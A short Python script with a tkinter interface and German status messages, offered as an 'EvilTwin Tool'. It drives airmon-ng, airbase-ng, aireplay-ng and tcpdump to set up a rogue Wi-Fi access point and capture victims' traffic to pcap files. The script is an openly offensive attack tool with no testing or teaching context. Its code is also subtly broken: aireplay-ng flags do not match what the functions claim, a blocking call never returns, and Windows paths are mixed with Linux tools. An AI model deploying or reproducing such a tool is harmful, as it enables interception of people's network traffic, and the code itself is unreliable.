import tkinter as tk
from tkinter import messagebox
import subprocess
import time
import os
import datetime

INTERFACE = "wlan0"
CHANNEL = 6
ESSID = "EvilTwin-AP"
BSSID = "00:11:22:33:44:55"
OUTPUT_DIR = os.path.join(os.getenv("USERPROFILE"), "Documents", "evil_twin_logs")

os.makedirs(OUTPUT_DIR, exist_ok=True)

def run_command(command):
    result = subprocess.run(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    return result

def start_monitor_mode():
    return run_command(f"airmon-ng start {INTERFACE}").returncode == 0

def start_evil_twin_ap():
    return run_command(f"airbase-ng -e \"{ESSID}\" -c {CHANNEL} {INTERFACE}").returncode == 0

def bind_clients():
    return run_command(f"aireplay-ng -D -e \"{ESSID}\" -c {BSSID} {INTERFACE}").returncode == 0

def enable_redirects():
    return run_command(f"aireplay-ng -F -e \"{ESSID}\" -c {BSSID} {INTERFACE}").returncode == 0

def capture_traffic():
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    pcap_file = os.path.join(OUTPUT_DIR, f"evil_twin_capture_{timestamp}.pcap")
    return run_command(f"tcpdump -i {INTERFACE} -w {pcap_file} -U").returncode == 0

def stop_monitor_mode():
    return run_command(f"airmon-ng stop {INTERFACE}").returncode == 0

def start_attack():
    if not start_monitor_mode():
        return
    if not start_evil_twin_ap():
        return
    if not bind_clients():
        return
    if not enable_redirects():
        return
    if not capture_traffic():
        return
    status_label.config(text="✅ Attack läuft. Drücke 'Beenden' um abzubrechen.")
    log_text.insert(tk.END, "Attack gestartet.\n")

def stop_attack():
    if not stop_monitor_mode():
        return
    status_label.config(text="🛑 Attack beendet.")
    log_text.insert(tk.END, "Attack beendet.\n")

root = tk.Tk()
root.title("EvilTwin Tool")
root.geometry("400x300")

status_label = tk.Label(root, text="Status: ")
status_label.pack(pady=10)

log_text = tk.Text(root, height=5, width=50)
log_text.pack(pady=5)

def start_button_click():
    start_attack()

def stop_button_click():
    stop_attack()

start_btn = tk.Button(root, text="Start", command=start_button_click)
start_btn.pack(side=tk.LEFT, padx=10, pady=10)

stop_btn = tk.Button(root, text="Stop", command=stop_button_click)
stop_btn.pack(side=tk.RIGHT, padx=10, pady=10)

root.mainloop()